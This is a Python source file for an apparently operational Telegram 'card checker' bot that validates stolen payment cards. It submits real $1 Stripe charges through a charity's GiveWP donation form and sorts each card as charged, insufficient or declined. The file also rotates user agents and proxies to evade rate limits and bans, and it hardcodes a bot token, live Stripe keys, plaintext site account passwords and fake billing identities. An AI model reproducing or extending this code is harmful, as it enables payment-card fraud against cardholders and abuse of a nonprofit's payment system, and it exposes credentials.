import asyncio
import json
import re
import os
import sys
import random
import signal
import time
import subprocess as sp
import requests
from datetime import datetime
from html import unescape
from collections import deque

try:
    sys.stdout.reconfigure(encoding='utf-8')
except AttributeError:
    pass

# ── auto-install dependencies ──────────────────────────────────────
try:
    from curl_cffi.requests import AsyncSession
    from fake_useragent import UserAgent
    from bs4 import BeautifulSoup
    from telegram import Update, InlineKeyboardButton, InlineKeyboardMarkup, error
    from telegram.ext import Application, CommandHandler, MessageHandler, filters, ContextTypes, CallbackQueryHandler
    from telegram.constants import ParseMode
except ImportError:
    import subprocess
    subprocess.run([sys.executable, "-m", "pip", "install",
                    "curl_cffi", "fake-useragent", "beautifulsoup4",
                    "python-telegram-bot", "-q"])
    from curl_cffi.requests import AsyncSession
    from fake_useragent import UserAgent
    from bs4 import BeautifulSoup
    from telegram import Update, InlineKeyboardButton, InlineKeyboardMarkup, error
    from telegram.ext import Application, CommandHandler, MessageHandler, filters, ContextTypes, CallbackQueryHandler
    from telegram.constants import ParseMode

# ═══════════════════════════════════════════════════════════════════
# ⚡ DARK TEAM CHECKER V3.0 PREMIUM
# ═══════════════════════════════════════════════════════════════════

BOT_VERSION = "3.0"
BOT_START_TIME = time.time()

BOT_TOKEN = "8878899543:AAEOUX8M8KvAfJ7RaClZuuUf_yLCyPH68a0"

DASHBOARD_UPDATE_INTERVAL = 5
CARD_PROCESSING_DELAY = 1.5

# Site Config
SITE_URL       = "https://potatosystems.xyz"
PRODUCT_URL    = "/spudnik-id-plate/"
PRODUCT_COLOR  = "Red"
PRODUCT_SKU    = "NP-01-RE"
SITE_ACCOUNTS = [
    {"email": "utamrvla5903@gmail.com", "password": "7600@@Khushi"},
    {"email": "khushvasant4@gmail.com", "password": "7600@@UtamZ"},
    {"email": "darkteam.acc1@gmail.com", "password": "DarkT3am@2024"},
    {"email": "darkteam.acc2@gmail.com", "password": "DarkT3am@2024"},
    {"email": "darkteam.acc3@gmail.com", "password": "DarkT3am@2024"},
    {"email": "darkteam.acc4@gmail.com", "password": "DarkT3am@2024"},
    {"email": "darkteam.acc5@gmail.com", "password": "DarkT3am@2024"},
]

_account_index = 0

def get_next_account():
    global _account_index
    account = SITE_ACCOUNTS[_account_index % len(SITE_ACCOUNTS)]
    _account_index += 1
    return account["email"], account["password"]

STRIPE_PK      = "pk_live_nzDqmO2ZvtnSvBbTxrwn61fk"
STRIPE_ACCOUNT = "acct_1P5VgxGNJC8zfKqG"
STORE_HASH     = "xjzwoieihr"
STORE_ID       = "1003169675"
STORE_NAME     = "Potato Systems Inc"

PRODUCT_NAME = "Spudnik ID Plate"
PRODUCT_PRICE = 5.00
SHIPPING_PRICE = 0.00
TAX_AMOUNT = 0.44
TOTAL_AMOUNT = 5.44

WELCOME_IMAGE = os.path.join(os.path.dirname(os.path.abspath(__file__)), "welcome.jpg")

PROXIES = [
    "",
]

# ═══════════════════════════════════════════════════════════════════
# ⚡ ANTI-FLOOD & ANTI-BAN SYSTEM
# ═══════════════════════════════════════════════════════════════════

class AntiFloodSystem:
    """Smart rate limiting with exponential backoff and pattern avoidance"""
    
    def __init__(self):
        self.ua = UserAgent()
        self.failure_count = 0
        self.last_429_time = 0
        self.backoff_multiplier = 1.0
        self.request_history = deque(maxlen=100)
        self.banned_proxies = set()
        self.proxy_index = 0
    
    def get_random_ua(self):
        """Get random User-Agent"""
        try:
            return self.ua.random
        except:
            agents = [
                'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/125.0.0.0 Safari/537.36',
                'Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/125.0.0.0 Safari/537.36',
                'Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/125.0.0.0 Safari/537.36',
                'Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:126.0) Gecko/20100101 Firefox/126.0',
                'Mozilla/5.0 (iPhone; CPU iPhone OS 17_5 like Mac OS X) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/17.5 Mobile/15E148 Safari/604.1',
                'Mozilla/5.0 (Linux; Android 14; SM-S918B) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/125.0.0.0 Mobile Safari/537.36',
            ]
            return random.choice(agents)
    
    def get_smart_delay(self):
        """Get smart delay with jitter and backoff"""
        base_delay = random.uniform(1.0, 2.0)
        jitter = random.uniform(0.1, 0.5)
        backoff = min(self.backoff_multiplier, 10.0)
        return (base_delay + jitter) * backoff
    
    def on_success(self):
        """Called on successful request"""
        self.failure_count = max(0, self.failure_count - 1)
        self.backoff_multiplier = max(1.0, self.backoff_multiplier * 0.8)
    
    def on_failure(self):
        """Called on failed request"""
        self.failure_count += 1
        self.backoff_multiplier = min(10.0, self.backoff_multiplier * 1.5)
    
    def on_rate_limit(self):
        """Called on 429 response"""
        self.last_429_time = time.time()
        self.backoff_multiplier = min(10.0, self.backoff_multiplier * 2.0)
        self.failure_count += 3
    
    def get_proxy(self):
        """Smart proxy rotation"""
        proxies = [p.strip() for p in PROXIES if p.strip() and p.strip() not in self.banned_proxies]
        if not proxies:
            return None
        self.proxy_index = (self.proxy_index + 1) % len(proxies)
        return proxies[self.proxy_index]
    
    def ban_proxy(self, proxy):
        """Ban a proxy that's getting blocked"""
        if proxy:
            self.banned_proxies.add(proxy)
    
    async def smart_sleep(self):
        """Sleep with smart delay"""
        delay = self.get_smart_delay()
        await asyncio.sleep(delay)
    
    def should_cooldown(self):
        """Check if we should take a longer cooldown"""
        if self.failure_count > 5:
            return True
        if time.time() - self.last_429_time < 60:
            return True
        return False
    
    async def cooldown(self):
        """Take a longer cooldown"""
        cooldown_time = min(120, 15 * self.backoff_multiplier)
        await asyncio.sleep(cooldown_time)
        self.failure_count = max(0, self.failure_count - 5)
        self.backoff_multiplier = max(1.0, self.backoff_multiplier * 0.5)

# Global anti-flood instance
anti_flood = AntiFloodSystem()

# ═════════════════════════════════════════════════════════════════
# GATE 2: STRIPE $1 DONATION (better-future.org) - ASYNC VERSION
# ═════════════════════════════════════════════════════════════════

GATE2_SITE_URL = 'https://better-future.org/donate/'
GATE2_BASE_URL = 'https://better-future.org'
GATE2_CLEAN_URL = 'https://better-future.org/donate/'
GATE2_IFRAME_URL = GATE2_SITE_URL
GATE2_DOMAIN = 'better-future.org'
GATE2_BROWSER_COOKIES = {}
GATE2_AMOUNT = 1.00

def gate2_extract_stripe_response(text):
    """Parse response from donation form submission - FIXED: Check ERRORS first, then success"""
    text_lower = text.lower()
    
    # ── STEP 1: Check for ERROR/DECLINE patterns FIRST ──
    # This is critical because the donation page ALWAYS contains words like
    # 'donation', 'receipt' in its CSS/HTML structure even on error pages
    
    # Check for give_errors or give_notices with error class
    error_patterns = [
        r'class="[^"]*give_errors[^"]*"[^>]*>(.*?)</(?:div|p|span)',
        r'class="[^"]*give-error[^"]*"[^>]*>(.*?)</(?:div|p|span)',
        r'give_error[^>]*>(.*?)</(?:div|p|span)',
        r'class="[^"]*give_notices[^"]*"[^>]*>\s*<p[^>]*class="[^"]*give_error[^"]*"[^>]*>(.*?)</p>',
        r'<p[^>]*class="[^"]*give_error[^"]*"[^>]*>(.*?)</p>',
        r'class="[^"]*give_notices[^"]*give_errors[^"]*"[^>]*>(.*?)</div>',
    ]
    
    error_text = None
    for pattern in error_patterns:
        error_div = re.search(pattern, text, re.DOTALL | re.IGNORECASE)
        if error_div:
            raw_error = error_div.group(1)
            clean_error = re.sub(r'<[^>]+>', '', raw_error)
            clean_error = unescape(clean_error).strip()
            clean_error = re.sub(r'\s+', ' ', clean_error)
            clean_error = clean_error.replace('Error:', '').replace('Error :', '').strip()
            if clean_error and len(clean_error) > 3:
                error_text = clean_error
                break
    
    # Also check for inline error text pattern
    if not error_text:
        # GiveWP often shows: "Error: There was an issue..."
        inline_error = re.search(r'Error\s*:?\s*There was an issue[^<]*(?:declined|failed|error)[^<]*', text, re.IGNORECASE)
        if inline_error:
            error_text = inline_error.group(0)
            error_text = error_text.replace('Error:', '').replace('Error :', '').strip()
    
    if not error_text:
        # Check for visible error text in body
        visible_error = re.search(r'(?:Your card was declined|card_declined|insufficient.funds|do.not.honor|expired.card|incorrect.cvc|stolen.card|lost.card|fraudulent)', text, re.IGNORECASE)
        if visible_error:
            # Get surrounding context
            idx = visible_error.start()
            context = text[max(0,idx-100):idx+300]
            context_clean = re.sub(r'<[^>]+>', ' ', context)
            context_clean = unescape(context_clean).strip()
            context_clean = re.sub(r'\s+', ' ', context_clean)
            error_text = context_clean[:200]
    
    if error_text:
        el = error_text.lower()
        if 'insufficient funds' in el or 'insufficient_funds' in el:
            return f"Declined | insufficient_funds | {error_text}"
        if 'your card was declined' in el or 'card was declined' in el:
            return f"Declined | generic_decline | {error_text}"
        if 'security code' in el or 'cvc' in el or 'cvv' in el or 'incorrect_cvc' in el:
            return f"Declined | incorrect_cvc | {error_text}"
        if 'card number is incorrect' in el or 'invalid card' in el or 'incorrect_number' in el:
            return f"Declined | incorrect_number | {error_text}"
        if 'expir' in el or 'expired_card' in el:
            return f"Declined | expired_card | {error_text}"
        if 'processing error' in el or 'processing_error' in el:
            return f"Declined | processing_error | {error_text}"
        if 'lost' in el or 'stolen' in el:
            return f"Declined | lost_card | {error_text}"
        if 'fraud' in el:
            return f"Declined | fraudulent | {error_text}"
        if 'do not honor' in el or 'do_not_honor' in el:
            return f"Declined | do_not_honor | {error_text}"
        if 'not supported' in el or 'card_not_supported' in el:
            return f"Declined | card_not_supported | {error_text}"
        if 'try again' in el or 'try_again' in el:
            return f"Declined | try_again_later | {error_text}"
        if 'limit' in el or 'exceed' in el or 'velocity' in el:
            return f"Declined | card_velocity_exceeded | {error_text}"
        if 'authentication' in el or '3d secure' in el:
            return f"Declined | authentication_required | {error_text}"
        if 'minimum donation' in el:
            return f"Gateway Error | {error_text}"
        if 'robot' in el or 'captcha' in el:
            return f"Gateway Error | {error_text}"
        if 'declined' in el:
            return f"Declined | generic_decline | {error_text}"
        return f"Declined | {error_text}"
    
    # ── STEP 2: Check for CLEAR SUCCESS patterns (only if NO errors found) ──
    # GiveWP confirmation page indicators
    # Note: Only match these if they appear as actual page content, not in CSS/JS
    
    # Check for success notice div specifically
    success_notice = re.search(r'class="[^"]*give_notices[^"]*give_notices__success[^"]*"[^>]*>(.*?)</div>', text, re.DOTALL | re.IGNORECASE)
    if success_notice:
        cn = re.sub(r'<[^>]+>', '', success_notice.group(1))
        cn = unescape(cn).strip()
        return f"Charged | {cn}" if cn else "Charged | Donation confirmed"
    
    # Check if URL redirected to confirmation page
    if 'donation-confirmation/' in text_lower and 'give-form-id' not in text:
        return "Charged | Donation confirmed (confirmation page)"
    if '/donation-confirmation' in text_lower and 'give_errors' not in text_lower:
        return "Charged | Donation confirmed (confirmation page)"
    if 'give-donation-confirmation-page' in text_lower:
        return "Charged | Donation confirmed (confirmation page)"
    
    # Check for actual confirmation page content (not just CSS references)
    # The confirmation page has a specific structure with receipt details
    confirmation_div = re.search(r'<div[^>]*id="[^"]*give-donation-confirmation[^"]*"[^>]*>(.*?)</div>', text, re.DOTALL | re.IGNORECASE)
    if confirmation_div:
        return "Charged | Donation confirmed"
    
    # Check for "Thank you for your donation" as actual visible text (not in CSS/JS)
    body_section = re.sub(r'<script[^>]*>.*?</script>', '', text, flags=re.DOTALL | re.IGNORECASE)
    body_section = re.sub(r'<style[^>]*>.*?</style>', '', body_section, flags=re.DOTALL | re.IGNORECASE)
    body_text_clean = re.sub(r'<[^>]+>', ' ', body_section)
    body_text_clean = unescape(body_text_clean)
    body_text_clean = re.sub(r'\s+', ' ', body_text_clean).strip()
    body_lower = body_text_clean.lower()
    
    if 'thank you for your support' in body_lower:
        return "Charged | Thank you for your support!"
    if 'thank you for your donation' in body_lower:
        return "Charged | Thank you for your donation"
    if 'donation has been processed' in body_lower:
        return "Charged | Donation processed"
    if 'payment successful' in body_lower:
        return "Charged | Payment successful"
    
    # ── STEP 3: If page is just the donation form again (no error, no success) ──
    # This means the form reloaded without processing - likely a gateway issue
    if 'give-form-id' in text and 'give_action' not in text_lower:
        # Check if it's just the form page with no result
        if 'Donation Amount' in text or 'Select Payment Method' in text:
            return "Error | Form reloaded without processing"
    
    # ── STEP 4: Last resort - return raw snippet ──
    if body_text_clean and len(body_text_clean) > 10:
        snippet = body_text_clean[:200]
        return f"Raw Response | {snippet}"
    
    return "Unknown Response | Empty or unrecognized page"


async def gate2_check_card_async(ccx):
    """Async version of gate2 card check using curl_cffi"""
    try:
        ccx = ccx.strip()
        parts = ccx.split('|')
        if len(parts) < 4: return 'INVALID_FORMAT'
        cc, mm, yy, cvv = parts[0], parts[1], parts[2], parts[3]
        yy_short = yy if len(yy) == 2 else yy[-2:]
        email = f'Ahmed{random.randint(100,999)}@gmail.com'
        
        ua = anti_flood.get_random_ua()
        proxy = anti_flood.get_proxy()
        proxy_dict = {"http": proxy, "https": proxy} if proxy else None
        
        async with AsyncSession(impersonate="chrome120", verify=False, proxies=proxy_dict, timeout=30) as session:
            # Get form data
            headers = {'User-Agent': ua, 'Accept': 'text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8'}
            r = await session.get(GATE2_IFRAME_URL, headers=headers)
            
            if r.status_code == 429:
                anti_flood.on_rate_limit()
                return 'Error | Rate limited - try again later'
            
            html = r.text
            if 'givewp-route=donation-form-view' in html and 'givewp-route-signature' not in html:
                fid = re.search(r'form-id[=]+(\d+)', html)
                if fid:
                    iframe = f'{GATE2_BASE_URL}/?givewp-route=donation-form-view&form-id={fid.group(1)}'
                    r2 = await session.get(iframe, headers=headers)
                    html = r2.text
            
            fp = re.search(r'name="give-form-id-prefix" value="(.*?)"', html)
            fi = re.search(r'name="give-form-id" value="(.*?)"', html)
            nc = re.search(r'name="give-form-hash" value="(.*?)"', html)
            pk = re.search(r'(pk_live_[A-Za-z0-9_-]+)', html)
            if not all([fp, fi, nc, pk]):
                return 'EXTRACT_FAILED | Could not get form data from site'
            
            sa = re.search(r'(acct_[A-Za-z0-9]+)', html)
            fp_val, fi_val, nc_val, pk_val = fp.group(1), fi.group(1), nc.group(1), pk.group(1)
            sa_val = sa.group(1) if sa else ''
            sa_param = f'&_stripe_account={sa_val}' if sa_val else ''
            
            # AJAX request
            headers_ajax = {
                'origin': GATE2_BASE_URL, 'referer': GATE2_SITE_URL,
                'sec-ch-ua': '"Chromium";v="137", "Not/A)Brand";v="24"',
                'sec-ch-ua-mobile': '?1', 'sec-ch-ua-platform': '"Android"',
                'user-agent': ua, 'x-requested-with': 'XMLHttpRequest',
            }
            data_ajax = {
                'give-honeypot': '', 'give-form-id-prefix': fp_val, 'give-form-id': fi_val,
                'give-form-title': 'Donation', 'give-current-url': GATE2_SITE_URL,
                'give-form-url': GATE2_SITE_URL, 'give-form-minimum': '1',
                'give-form-maximum': '1000000', 'give-form-hash': nc_val,
                'give-price-id': 'custom', 'give-amount': '1',
                'give_stripe_payment_method': '', 'payment-mode': 'stripe',
                'give_first': 'Ahmed', 'give_last': 'Ahmed', 'give_email': email,
                'give_comment': '', 'card_name': 'Ahmed', 'billing_country': 'CA',
                'card_address': 'Ahmed sj', 'card_address_2': '', 'card_city': 'Toronto',
                'card_state': 'ON', 'card_zip': 'M5V 3L9', 'give_action': 'purchase',
                'give-gateway': 'stripe', 'action': 'give_process_donation', 'give_ajax': 'true',
            }
            await session.post(f'{GATE2_BASE_URL}/wp-admin/admin-ajax.php', headers=headers_ajax, data=data_ajax)
            
            # Stripe payment method - MUST use Stripe-Account header
            headers_stripe = {
                'accept': 'application/json',
                'content-type': 'application/x-www-form-urlencoded',
                'origin': 'https://js.stripe.com', 'referer': 'https://js.stripe.com/',
                'user-agent': ua,
                'Stripe-Account': sa_val,
            }
            stripe_data = (
                f'type=card'
                f'&card[number]={cc}&card[cvc]={cvv}&card[exp_month]={mm}&card[exp_year]={yy_short}'
                f'&billing_details[name]=Ahmed+Ahmed'
                f'&billing_details[email]={email}'
                f'&billing_details[address][line1]=Ahmed+sj'
                f'&billing_details[address][line2]='
                f'&billing_details[address][city]=Toronto'
                f'&billing_details[address][state]=ON'
                f'&billing_details[address][postal_code]=M5V+3L9'
                f'&billing_details[address][country]=CA'
                f'&guid=d4c7a0fe-24a0-4c2f-{random.randint(1000,9999)}-{random.randint(100000000000,999999999999)}'
                f'&muid=3b562720-d431-4fa4-{random.randint(1000,9999)}-{random.randint(100000000000,999999999999)}'
                f'&sid=70a0ddd2-988f-425f-{random.randint(1000,9999)}-{random.randint(100000000000,999999999999)}'
                f'&payment_user_agent=stripe.js%2Fbe19512f6e%3B+stripe-js-v3%2Fbe19512f6e%3B+card-element'
                f'&referrer=https%3A%2F%2Fbetter-future.org%2Fdonate%2F'
                f'&time_on_page={random.randint(30000,90000)}'
                f'&key={pk_val}'
            )
            
            e = await session.post('https://api.stripe.com/v1/payment_methods', headers=headers_stripe, data=stripe_data)
            sr = e.json()
            if 'error' in sr:
                em = sr['error'].get('message', 'Unknown')
                ec = sr['error'].get('code', 'unknown')
                ed = sr['error'].get('decline_code', '')
                anti_flood.on_failure()
                return f"Stripe Error | Code: {ec} | Decline: {ed} | Message: {em}"
            
            pm_id = sr['id']
            
            # Final form submission
            headers_final = {
                'accept': 'text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8',
                'content-type': 'application/x-www-form-urlencoded',
                'origin': GATE2_BASE_URL, 'referer': GATE2_SITE_URL,
                'user-agent': ua,
            }
            params_final = {'payment-mode': 'stripe', 'form-id': fi_val}
            data_final = {
                'give-honeypot': '', 'give-form-id-prefix': fp_val, 'give-form-id': fi_val,
                'give-form-title': 'Donation', 'give-current-url': GATE2_SITE_URL,
                'give-form-url': GATE2_SITE_URL, 'give-form-minimum': '1',
                'give-form-maximum': '1000000', 'give-form-hash': nc_val,
                'give-price-id': 'custom', 'give-amount': '1',
                'give_stripe_payment_method': pm_id, 'payment-mode': 'stripe',
                'give_first': 'Ahmed', 'give_last': 'Ahmed', 'give_email': email,
                'give_comment': '', 'card_name': 'Ahmed', 'billing_country': 'CA',
                'card_address': 'Ahmed sj', 'card_address_2': '', 'card_city': 'Toronto',
                'card_state': 'ON', 'card_zip': 'M5V 3L9', 'give_action': 'purchase',
                'give-gateway': 'stripe',
            }
            r4 = await session.post(GATE2_CLEAN_URL, params=params_final, headers=headers_final, data=data_final, allow_redirects=True)
            
            if r4.status_code in [301, 302, 303, 307, 308]:
                redirect_url = r4.headers.get('Location', '')
                if redirect_url:
                    if not redirect_url.startswith('http'):
                        redirect_url = f"{GATE2_BASE_URL}{redirect_url}"
                    r4 = await session.get(redirect_url, headers=headers_final)
            
            if r4.status_code == 200 and r4.text:
                result = gate2_extract_stripe_response(r4.text)
                if result.startswith("Charged"):
                    anti_flood.on_success()
                return result
            elif r4.status_code == 429:
                anti_flood.on_rate_limit()
                return 'Error | Rate limited'
            elif r4.status_code == 200 and not r4.text:
                return "Unknown Response | Empty page returned"
            else:
                return f"HTTP Error | Status: {r4.status_code}"
    except asyncio.TimeoutError:
        return 'Error | Request timed out'
    except Exception as e:
        anti_flood.on_failure()
        return f'Error | {str(e)[:100]}'


# Sync wrapper for backward compatibility
def gate2_check_card(ccx):
    """Sync wrapper - runs async version"""
    try:
        loop = asyncio.get_event_loop()
        if loop.is_running():
            import concurrent.futures
            with concurrent.futures.ThreadPoolExecutor() as pool:
                future = pool.submit(asyncio.run, gate2_check_card_async(ccx))
                return future.result(timeout=60)
        else:
            return asyncio.run(gate2_check_card_async(ccx))
    except Exception as e:
        return f'Error | {str(e)[:100]}'

# ═══════════════════════════════════════════════════════════════════
# OWNER & PERMISSION SYSTEM
# ═══════════════════════════════════════════════════════════════════

OWNER_ID = 6579152790

allowed_users = {OWNER_ID}
PERMISSION_FILE = os.path.join(os.path.dirname(os.path.abspath(__file__)), "permissions.json")

def load_permissions():
    global allowed_users
    try:
        if os.path.exists(PERMISSION_FILE):
            with open(PERMISSION_FILE, "r") as f:
                data = json.load(f)
                allowed_users = set(data.get("allowed_users", []))
                allowed_users.add(OWNER_ID)
    except:
        allowed_users = {OWNER_ID}

def save_permissions():
    try:
        with open(PERMISSION_FILE, "w") as f:
            json.dump({"allowed_users": list(allowed_users)}, f)
    except:
        pass

def is_authorized(chat_id):
    return chat_id in allowed_users

def is_owner(chat_id):
    return chat_id == OWNER_ID

# ═══════════════════════════════════════════════════════════════════
# MULTI-USER STATE MANAGEMENT
# ═══════════════════════════════════════════════════════════════════

user_states = {}
TELEGRAM_API_CALL_LIMIT = 28
TELEGRAM_API_CALL_INTERVAL = 60 / TELEGRAM_API_CALL_LIMIT

# Global Telegram Rate Limiter
class TelegramGlobalRateLimiter:
    def __init__(self, limit=25):
        self.limit = limit
        self.tokens = limit
        self.last_update = time.time()
        self.lock = asyncio.Lock()

    async def acquire(self):
        async with self.lock:
            now = time.time()
            elapsed = now - self.last_update
            self.tokens = min(self.limit, self.tokens + elapsed * self.limit)
            self.last_update = now
            if self.tokens < 1:
                wait_time = (1 - self.tokens) / self.limit
                await asyncio.sleep(wait_time)
                now = time.time()
                elapsed = now - self.last_update
                self.tokens = min(self.limit, self.tokens + elapsed * self.limit)
                self.last_update = now
            self.tokens -= 1

telegram_global_limiter = TelegramGlobalRateLimiter(25)

telegram_api_last_call = {}
checkout_semaphore = asyncio.Semaphore(3)
user_checkout_locks = {}

def get_user_state(chat_id):
    if chat_id not in user_states:
        user_states[chat_id] = {
            "checking_active": False,
            "stop_requested": False,
            "stats": {"charged": 0, "insufficient": 0, "declined": 0, "checked": 0, "total": 0, "skipped": 0},
            "charged_cards": [],
            "insufficient_cards": [],
            "declined_cards": [],
            "start_time": None,
            "dashboard_msg_id": None,
            "current_checking_card": None,
            "last_results": [],
            "cooldown_until": None,
        }
    return user_states[chat_id]

def reset_user_state(chat_id):
    state = get_user_state(chat_id)
    state["checking_active"] = False
    state["stop_requested"] = False
    state["stats"] = {"charged": 0, "insufficient": 0, "declined": 0, "checked": 0, "total": 0, "skipped": 0}
    state["charged_cards"] = []
    state["insufficient_cards"] = []
    state["declined_cards"] = []
    state["start_time"] = None
    state["dashboard_msg_id"] = None
    state["current_checking_card"] = None
    state["last_results"] = []
    return state


# ═══════════════════════════════════════════════════════════════════
# UTILITY FUNCTIONS
# ═══════════════════════════════════════════════════════════════════

def get_proxy():
    return anti_flood.get_proxy()

US_ADDRESSES = [
    {"first": "John",    "last": "Smith",    "add1": "123 Main St",     "city": "Portland",       "state": "ME", "zip": "04101", "phone": "2075550101"},
    {"first": "Emily",   "last": "Johnson",  "add1": "456 Oak Avenue",  "city": "Bangor",         "state": "ME", "zip": "04401", "phone": "2075550202"},
    {"first": "Michael", "last": "Williams", "add1": "789 Pine Road",   "city": "Lewiston",       "state": "ME", "zip": "04240", "phone": "2075550303"},
    {"first": "Sarah",   "last": "Brown",    "add1": "321 Elm Street",  "city": "Augusta",        "state": "ME", "zip": "04330", "phone": "2075550404"},
    {"first": "David",   "last": "Garcia",   "add1": "654 Maple Drive", "city": "Biddeford",      "state": "ME", "zip": "04005", "phone": "2075550505"},
    {"first": "Jessica", "last": "Miller",   "add1": "987 Cedar Lane",  "city": "Sanford",        "state": "ME", "zip": "04073", "phone": "2075550606"},
    {"first": "Alex",    "last": "Davis",    "add1": "111 Birch Blvd",  "city": "South Portland", "state": "ME", "zip": "04106", "phone": "2075550707"},
    {"first": "Lisa",    "last": "Wilson",   "add1": "222 Walnut Way",  "city": "Auburn",         "state": "ME", "zip": "04210", "phone": "2075550808"},
    {"first": "James",   "last": "Taylor",   "add1": "333 Spruce St",   "city": "Scarborough",    "state": "ME", "zip": "04074", "phone": "2075550909"},
    {"first": "Anna",    "last": "Anderson", "add1": "444 Willow Ave",  "city": "Saco",           "state": "ME", "zip": "04072", "phone": "2075551010"},
]

def get_random_info():
    addr = random.choice(US_ADDRESSES)
    suffix = random.randint(10, 999)
    email = f"{addr['first'].lower()}.{addr['last'].lower()}{suffix}@gmail.com"
    return {**addr, "email": email, "country": "US"}

def is_valid_card(card_line):
    parts = card_line.strip().split("|")
    if len(parts) != 4:
        return False
    cc, mon, year, cvv = parts
    if not cc.isdigit() or len(cc) < 15 or len(cc) > 19:
        return False
    if not mon.isdigit() or int(mon) < 1 or int(mon) > 12:
        return False
    if not year.isdigit():
        return False
    if not cvv.isdigit() or len(cvv) < 3:
        return False
    return True

def get_card_brand(cc):
    if cc.startswith('4'):
        return "💠 VISA"
    elif cc.startswith(('51', '52', '53', '54', '55')):
        return "🔴 MASTERCARD"
    elif cc.startswith(('34', '37')):
        return "🟡 AMEX"
    elif cc.startswith('6'):
        return "🟠 DISCOVER"
    elif cc.startswith(('35', '2131', '1800')):
        return "🟣 JCB"
    elif cc.startswith(('30', '36', '38')):
        return "🟤 DINERS"
    else:
        return "⚪ UNKNOWN"

def mask_card(cc):
    if len(cc) < 8:
        return cc
    return cc[:6] + "••••" + cc[-4:]

def progress_bar(pct, width=20):
    filled = int(width * pct / 100)
    empty = width - filled
    return "█" * filled + "░" * empty

def get_success_rate(stats):
    total_checked = stats['charged'] + stats['insufficient'] + stats['declined']
    if total_checked == 0:
        return 0.0
    return (stats['charged'] / total_checked) * 100

def get_live_rate(stats):
    total_checked = stats['charged'] + stats['insufficient'] + stats['declined']
    if total_checked == 0:
        return 0.0
    return ((stats['charged'] + stats['insufficient']) / total_checked) * 100

def to_cents(v):
    if isinstance(v, dict):
        v = v.get("value", 0)
    v = float(v or 0)
    return int(v * 100) if v < 500 else int(v)

def get_uptime():
    """Get bot uptime string"""
    elapsed = time.time() - BOT_START_TIME
    hrs, rem = divmod(int(elapsed), 3600)
    mins, secs = divmod(rem, 60)
    if hrs > 0:
        return f"{hrs}h {mins}m"
    return f"{mins}m {secs}s"

async def send_telegram_message_with_rate_limit(bot, chat_id, text, parse_mode=None, reply_markup=None):
    global telegram_api_last_call
    await telegram_global_limiter.acquire()
    current_time = time.time()
    last_call_time = telegram_api_last_call.get(chat_id, 0)
    time_since_last_call = current_time - last_call_time

    if time_since_last_call < TELEGRAM_API_CALL_INTERVAL:
        await asyncio.sleep(TELEGRAM_API_CALL_INTERVAL - time_since_last_call)

    for attempt in range(3):
        try:
            msg = await bot.send_message(chat_id=chat_id, text=text, parse_mode=parse_mode, reply_markup=reply_markup)
            telegram_api_last_call[chat_id] = time.time()
            return msg
        except error.RetryAfter as e:
            await asyncio.sleep(e.retry_after + 1)
        except error.TimedOut:
            await asyncio.sleep(3)
        except Exception as e:
            print(f"Error sending message to {chat_id}: {e}")
            return None
    return None

async def edit_telegram_message_with_rate_limit(bot, chat_id, message_id, text, parse_mode=None, reply_markup=None):
    global telegram_api_last_call
    await telegram_global_limiter.acquire()
    current_time = time.time()
    last_call_time = telegram_api_last_call.get(chat_id, 0)
    time_since_last_call = current_time - last_call_time

    if time_since_last_call < TELEGRAM_API_CALL_INTERVAL:
        await asyncio.sleep(TELEGRAM_API_CALL_INTERVAL - time_since_last_call)

    for attempt in range(3):
        try:
            msg = await bot.edit_message_text(chat_id=chat_id, message_id=message_id, text=text, parse_mode=parse_mode, reply_markup=reply_markup)
            telegram_api_last_call[chat_id] = time.time()
            return msg
        except error.RetryAfter as e:
            await asyncio.sleep(e.retry_after + 1)
        except error.TimedOut:
            await asyncio.sleep(3)
        except Exception as e:
            return None
    return None

def sf_headers(session, extra=None):
    xsrf = session.cookies.get("XSRF-TOKEN", "")
    sf_csrf = session.cookies.get("SF-CSRF-TOKEN", "")
    h = {
        "Accept": "application/json",
        "Accept-Language": "en-US,en;q=0.9",
        "X-XSRF-TOKEN": xsrf,
        "X-SF-CSRF-TOKEN": sf_csrf,
        "Origin": SITE_URL,
        "Referer": f"{SITE_URL}/checkout",
        "User-Agent": anti_flood.get_random_ua(),
        "X-Checkout-SDK-Version": "1.894.1",
    }
    if extra:
        h.update(extra)
    return h

def get_basic_bin_info(bin_number):
    bin_str = str(bin_number)
    if bin_str.startswith('4'):
        brand = "VISA"
    elif bin_str.startswith(('51', '52', '53', '54', '55')):
        brand = "MASTERCARD"
    elif bin_str.startswith(('34', '37')):
        brand = "AMEX"
    elif bin_str.startswith('6'):
        brand = "DISCOVER"
    elif bin_str.startswith(('35', '2131', '1800')):
        brand = "JCB"
    elif bin_str.startswith(('30', '36', '38')):
        brand = "DINERS"
    else:
        brand = "UNKNOWN"
    return {
        "bin": bin_str[:6], "brand": brand, "type": "UNKNOWN",
        "level": "UNKNOWN", "bank": "UNKNOWN", "country": "UNKNOWN",
        "country_code": "XX", "currency": "USD"
    }

async def lookup_bin_api(bin_number):
    bin_str = str(bin_number)[:6]
    try:
        async with AsyncSession(impersonate="chrome120", verify=False, timeout=10) as session:
            r = await session.get(f"https://lookup.binlist.net/{bin_str}", headers={
                "Accept-Version": "3",
                "User-Agent": anti_flood.get_random_ua()
            })
            if r.status_code == 200:
                data = r.json()
                return {
                    "bin": bin_str,
                    "brand": (data.get("scheme") or "UNKNOWN").upper(),
                    "type": (data.get("type") or "UNKNOWN").upper(),
                    "level": (data.get("brand") or "UNKNOWN").upper(),
                    "bank": data.get("bank", {}).get("name", "UNKNOWN") if data.get("bank") else "UNKNOWN",
                    "country": data.get("country", {}).get("name", "UNKNOWN") if data.get("country") else "UNKNOWN",
                    "country_code": data.get("country", {}).get("alpha2", "XX") if data.get("country") else "XX",
                    "country_emoji": data.get("country", {}).get("emoji", "\U0001f3f3\ufe0f") if data.get("country") else "\U0001f3f3\ufe0f",
                    "prepaid": "Yes" if data.get("prepaid") else "No",
                    "currency": data.get("country", {}).get("currency", "USD") if data.get("country") else "USD",
                }
    except:
        pass
    basic = get_basic_bin_info(bin_str)
